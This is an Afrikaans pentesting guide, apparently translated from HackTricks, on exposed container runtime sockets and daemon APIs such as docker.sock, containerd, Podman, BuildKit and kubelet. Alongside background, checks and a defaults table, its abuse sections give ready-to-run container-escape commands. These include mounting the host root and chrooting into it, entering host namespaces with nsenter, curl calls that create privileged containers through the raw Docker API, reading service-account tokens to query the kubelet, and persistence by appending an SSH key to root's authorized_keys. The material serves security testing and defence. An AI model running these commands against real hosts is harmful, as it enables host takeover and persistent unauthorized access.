# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Blootstelling van Runtime-API’s en Daemons

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

Baie werklike kompromitterings van houers begin glad nie met ’n naamruimtevansnapping nie. Hulle begin met toegang tot die runtime-beheervlak. As ’n werklas met `dockerd`, `containerd`, CRI-O, Podman of kubelet kan kommunikeer via ’n gemonteerde Unix-sok of ’n blootgestelde TCP-luisteraar, kan die aanvaller moontlik ’n nuwe houer met groter voorregte aanvra, die gasheerlêerstelsel monteer, by gasheernaamruimtes aansluit of sensitiewe nodusinligting bekom. In sulke gevalle is die runtime-API die werklike sekuriteitsgrens, en is dit funksioneel byna dieselfde as om die gasheer te kompromitteer.

Daarom behoort blootstelling van runtimesokke apart van kernbeskermings gedokumenteer te word. ’n Houer met gewone seccomp-, vermoë- en MAC-inperking kan steeds net een API-oproep van ’n kompromittering van die gasheer verwyder wees as `/var/run/docker.sock` of `/run/containerd/containerd.sock` daarin gemonteer is. Die kernisolasie van die huidige houer kan presies soos ontwerp werk, terwyl die runtime-bestuursvlak steeds ten volle blootgestel is.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Toegangsmodelle vir Daemons

Docker Engine stel sy bevoorregte API tradisioneel bloot deur die plaaslike Unix-sok by `unix:///var/run/docker.sock`. Histories is dit ook op afstand blootgestel deur TCP-luisteraars soos `tcp://0.0.0.0:2375` of ’n TLS-beskermde luisteraar op `2376`. As die daemon op afstand blootgestel word sonder sterk TLS en kliëntstawing, word die Docker-API in werklikheid ’n afgeleë wortelvlak-koppelvlak.

containerd, CRI-O, Podman en kubelet stel soortgelyke hoë-impak-aanvalsoppervlakke bloot. Die name en werkvloeie verskil, maar die beginsel bly dieselfde. As die koppelvlak die oproeper toelaat om werklaste te skep, gasheerpaadjies te monteer, geloofsbriewe te bekom of lopende houers te verander, is dit ’n bevoorregte bestuurskanaal en moet dit dienooreenkomstig behandel word.

’n Web-UI vir houerbestuur kan dieselfde grens blootstel sonder om die plaaslike rekening direkte toegang tot die sok te gee. Byvoorbeeld, [Portainer-kwessie #493](https://github.com/portainer/portainer/issues/493) het ’n herstel van die administrateurwagwoord sonder stawing in ’n verouderde 1.11.1-bou gedokumenteer. Behandel ’n plaaslik bereikbare UI slegs as ’n leidraad vir verdere ondersoek: bevestig die geïnstalleerde bou en stawingsgedrag, werklike administrateurbeheer, en of die bestuurde eindpunt houers met ’n skryfbare gasheer-bindmontering kan skep. [Portainer dokumenteer](https://docs.portainer.io/admin/environments/add/docker/socket) dat sok-ondersteunde bestuur toegang tot die Docker-sok vereis; ’n wortellose of beperkte eindpunt verander die impak op die gasheer. Moenie die stawingsfout of wortelvlaktoegang tot die gasheer aflei bloot uit ’n prosesnaam, poort of weergawestring nie.

Algemene plaaslike paadjies wat die moeite werd is om na te gaan, is:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Ouer of meer gespesialiseerde stapels kan ook eindpunte soos `dockershim.sock`, `frakti.sock` of `rktlet.sock` blootstel. Dit kom minder algemeen voor in moderne omgewings, maar wanneer hulle teëgekom word, moet hulle met dieselfde omsigtigheid behandel word omdat hulle runtime-beheervlakke verteenwoordig, nie gewone toepassingsokke nie.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Valideer ekwivalente Docker-API-monteringvorme by die bestuursinstaanbediener

’n Bestuurskoppelvlak kan die skep van houers toelaat, maar gasheer-bindmonterings verbied. Beide `HostConfig.Binds`-stringe en `HostConfig.Mounts`-objekte kan bindmonterings via die Docker-API aanvra. ’n Portainer-instaanbediener vir die skep van houers het `Binds` nagegaan, maar `Mounts`-inskrywings met `Type: "bind"` misgekyk. ’n Geverifieerde nie-administrateur met regte om houers te skep, kon die alternatiewe veld gebruik ondanks die bindmonteringsbeperking.<sup>[[3]](#references)[[4]](#references)</sup> Die relevante fragment van die versoekliggaam is:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

As die betrokke instaanbediener die versoek aanvaar, monteer die daemon die bron met sy eie voorregte; ’n lees-skryf-montering kan gasheerlêers aan die houer blootstel. Dit is ’n gaping in instaanbedienermagtiging, nie ongemagtigde toegang tot die Docker-daemon nie. Toets albei API-vorms wanneer jy die instaanbediener se bindmonteringsbeperking beoordeel.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Veilige afstandtoegang

As ’n daemon buite die plaaslike sok blootgestel moet word, moet die verbinding met TLS beveilig word en verkieslik ook wedersydse verifikasie gebruik, sodat die daemon die kliënt verifieer en die kliënt die daemon verifieer. Die ou gewoonte om die Docker-daemon gerieflikheidshalwe op gewone HTTP oop te stel, is een van die gevaarlikste foute in houeradministrasie, omdat die API-oppervlak genoeg vermoëns bied om bevoorregte houers direk te skep.

Die historiese Docker-konfigurasiem patroon het so gelyk:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Op gasheerstelsels wat op systemd gebaseer is, kan daemonkommunikasie ook as `fd://` verskyn; dit beteken dat die proses ’n vooraf oopgemaakte sok van systemd erf eerder as om self direk daaraan te bind. Die belangrike les gaan nie oor die presiese sintaksis nie, maar oor die sekuriteitsgevolg. Sodra die daemon buite ’n plaaslike sok met streng toestemmings luister, word vervoersekuriteit en kliëntverifikasie verpligtend eerder as opsionele verdere beveiliging.

## <span class="translation-source-anchor" id="abuse"></span>Misbruik

As ’n looptydsok beskikbaar is, bevestig watter een dit is, of ’n versoenbare kliënt bestaan en of rou HTTP- of gRPC-toegang moontlik is:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Hierdie opdragte is nuttig omdat hulle onderskei tussen ’n dooie pad, ’n gemonteerde maar ontoeganklike sok en ’n aktiewe bevoorregte API. As die kliënt slaag, is die volgende vraag of die API ’n nuwe houer met ’n gasheer-bindmontering of gedeelde gasheernaamruimte kan begin.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Wanneer geen kliënt geïnstalleer is nie

Die afwesigheid van `docker`, `podman` of ’n ander gebruikersvriendelike CLI beteken nie dat die sok veilig is nie. Docker Engine gebruik HTTP oor sy Unix-sok, en Podman stel sowel ’n Docker-versoenbare API as ’n Libpod-eie API beskikbaar via `podman system service`. Dit beteken dat ’n minimale omgewing met slegs `curl` steeds genoeg kan wees om die daemon aan te stuur:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Vir PHP-kode-uitvoering wat deur `open_basedir` beperk word, [bly Unix-sokverbindings ’n afsonderlike roete](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir) wanneer die PHP-proses OS-toestemming het om te koppel.

Dit is belangrik tydens ná-uitbuiting, want verdedigers verwyder soms die gewone kliëntbinêre lêers, maar laat die bestuursok gemonteer. Onthou op Podman-gashere dat die waardevolle pad tussen rootful- en rootless-ontplooiings verskil: `unix:///run/podman/podman.sock` vir rootful-diensinstansies en `unix://$XDG_RUNTIME_DIR/podman/podman.sock` vir rootless-instansies.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Volledige voorbeeld: Van Docker-sok na worteltoegang op die gasheer

As `docker.sock` bereikbaar is, is die klassieke ontsnapping om ’n nuwe houer te begin wat die gasheer se wortellêerstelsel koppel en dan daarin in te `chroot`:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Dit bied direkte uitvoering as wortel op die gasheer deur die Docker-daemon. Die impak is nie beperk tot die lees van lêers nie. Sodra die aanvaller binne die nuwe houer is, kan hy gasheerlêers wysig, geloofsbriewe insamel, volharding installeer of bykomende bevoorregte werkladings begin.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Volledige voorbeeld: Van Docker-sok na naamruimtes op die gasheer

As die aanvaller eerder naamruimtes wil betree as om slegs lêerstelseltoegang te hê:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Hierdie metode bereik die gasheer deur die looptydomgewing te vra om ’n nuwe houer met eksplisiete blootstelling van gasheernaamruimtes te skep, eerder as om die huidige houer uit te buit.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Docker-sok-volhardingspatroon

Looptydbeheer kan ook vir volharding gebruik word, eerder as vir ’n eenmalige dop. Die algemene patroon is om ’n helperhouer met ’n gasheerkoppeling te skep, gemagtigde toegangsmateriaal of ’n opstart-haak in die gekoppelde gasheerlêerstelsel te skryf, en dan te bevestig dat die gasheer dit gebruik.

Voorbeeldstruktuur:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

Dieselfde idee kan, afhangend van wat die operateur wil bewys, op systemd-eenhede, cron-brokkies, toepassing se opstartlêers of SSH-sleutels gerig word. Die belangrike punt is dat die volgehoue verandering deur die looptyddaemon se lêerstelselgesag op gasheervlak aangebring word, nie deur ekstra voorregte in die oorspronklike houer nie.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Rou Docker-API-helperpivot

Wanneer die Docker CLI ontbreek, kan dieselfde helpervloei met ’n gasheerkoppeling deur HTTP oor die Unix-sok beheer word. Die algemene vloei is: bevestig die API, skep ’n helperhouer met ’n gasheer-bindkoppeling, begin dit, skep ’n exec-instansie en begin daardie exec.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Die finale `/exec/<id>/start`-versoek hang af van die teruggestuurde exec-ID, maar die sekuriteitspunt is onafhanklik van die presiese JSON-verwerking: rou API-toegang tot ’n Docker-daemon wat as wortel loop, is genoeg om ’n sterker helperwerklading aan te vra.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Volledige voorbeeld: containerd-sok

’n Gekoppelde `containerd`-sok is gewoonlik net so gevaarlik:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

As ’n kliënt wat meer soos Docker werk beskikbaar is, kan `nerdctl` geriefliker wees as `ctr`, omdat dit bekende vlae soos `--privileged`, `--pid=host` en `-v` bied:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Die impak is weer eens kompromittering van die gasheer. Selfs al ontbreek Docker-spesifieke gereedskap, kan ’n ander looptyd-API steeds dieselfde administratiewe mag bied. Op Kubernetes-nodusse kan `crictl` ook voldoende wees vir verkenning en interaksie met houers, omdat dit direk met die CRI-eindpunt kommunikeer.

### <span class="translation-source-anchor" id="buildkit-socket"></span>BuildKit-sok

`buildkitd` is maklik om mis te kyk omdat mense dit dikwels beskou as "net die bouagterkant", maar die daemon is steeds ’n bevoorregte beheerlaag. ’n Bereikbare `buildkitd.sock` kan ’n aanvaller toelaat om arbitrêre boustappe uit te voer, werkervermoëns te inspekteer, plaaslike kontekste uit die gekompromitteerde omgewing te gebruik, en gevaarlike toestemmings soos `network.host` of `security.insecure` aan te vra wanneer die daemon so gekonfigureer is dat dit dit toelaat.

Nuttige eerste interaksies is:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

As die daemon bouversoeke aanvaar, toets of onveilige toestemmings beskikbaar is:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Die presiese impak hang af van die daemon se konfigurasie, maar ’n BuildKit-diens wat as wortel loop en permissiewe toestemmings het, is nie ’n onskadelike gerief vir ontwikkelaars nie. Behandel dit as nog ’n waardevolle administratiewe aanvalsvlak, veral op CI-uitvoerders en gedeelde bou-nodusse.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>Kubelet-API oor TCP

Die kubelet is nie ’n houerlooptyd nie, maar dit is steeds deel van die nodusbestuursvlak en vorm dikwels deel van dieselfde bespreking oor vertrouensgrense. As die kubelet se veilige poort `10250` vanaf die werklading bereikbaar is, of as nodusbewyse, kubeconfigs of instaanbedienerregte blootgestel word, kan die aanvaller moontlik Pods opspoor, logs ophaal, of opdragte uitvoer in houers op die plaaslike nodus sonder om ooit die Kubernetes API-bediener se toelatingspad te gebruik.

Begin met eenvoudige verkenning:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

As die kubelet- of API-bediener-instaanbedienerpad `exec` magtig, kan ’n kliënt wat WebSocket ondersteun dit gebruik om kode in ander houers op die nodus uit te voer. Dit is ook waarom `nodes/proxy` met slegs `get`-toestemming gevaarliker is as wat dit klink: die versoek kan steeds kubelet-eindpunte bereik wat opdragte uitvoer, en daardie direkte kubelet-interaksies verskyn nie in gewone Kubernetes-ouditlogboeke nie.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Kontroles

Die doel van hierdie kontroles is om vas te stel of die houer enige bestuursvlak kan bereik wat buite die vertrouensgrens moes gebly het.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Wat hier interessant is:

- ’n Gemonteerde looptydsok is gewoonlik ’n direkte administratiewe vermoë, eerder as blote inligtingsblootstelling.
- ’n TCP-luisteraar op `2375` sonder TLS moet as ’n toestand van afstandskompromittering beskou word.
- Omgewingsveranderlikes soos `DOCKER_HOST` wys dikwels dat die werklading doelbewus ontwerp is om met die gasheer se looptyd te kommunikeer.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Looptydstandaarde

| Looptyd / platform | Verstektoestand | Verstekgedrag | Algemene handmatige verswakking |
| --- | --- | --- | --- |
| Docker Engine | Plaaslike Unix-sok by verstek | `dockerd` luister op die plaaslike sok en die daemon loop gewoonlik as root | montering van `/var/run/docker.sock`, blootstelling van `tcp://...:2375`, swak of ontbrekende TLS op `2376` |
| Podman | CLI sonder daemon by verstek | Geen langlewende bevoorregte daemon word vir gewone plaaslike gebruik vereis nie; API-sokke kan steeds blootgestel word wanneer `podman system service` geaktiveer is | blootstelling van `podman.sock`, die diens wyd beskikbaar stel, rootful API-gebruik |
| containerd | Plaaslike bevoorregte sok | Administratiewe API wat via die plaaslike sok blootgestel word en gewoonlik deur hoërvlaknutsgoed gebruik word | montering van `containerd.sock`, breë toegang tot `ctr` of `nerdctl`, blootstelling van bevoorregte naamruimtes |
| CRI-O | Plaaslike bevoorregte sok | Die CRI-eindpunt is bedoel vir vertroude komponente wat plaaslik op die nodus werk | montering van `crio.sock`, blootstelling van die CRI-eindpunt aan onvertroude werkladings |
| Kubernetes-kubelet | Plaaslike bestuurs-API van die nodus | Die kubelet behoort nie breedweg vanaf Pods bereikbaar te wees nie; toegang kan podtoestand, aanmeldbewyse en uitvoeringsfunksies blootlê, afhangend van authn/authz | montering van kubelet-sokke of -sertifikate, swak kubelet-verifikasie, gasheernetwerk plus ’n bereikbaar kubelet-eindpunt |



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [uitbuiting van containerd-sok deel 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Risiko’s van omseiling van die Kubernetes API-bediener](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Portainer-veiligheidsadvies - Omseiling van bind-mount-beperking via HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Virtualiseringsekuriteit: ESXi- en Proxmox-lospryswarevoorvalle](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
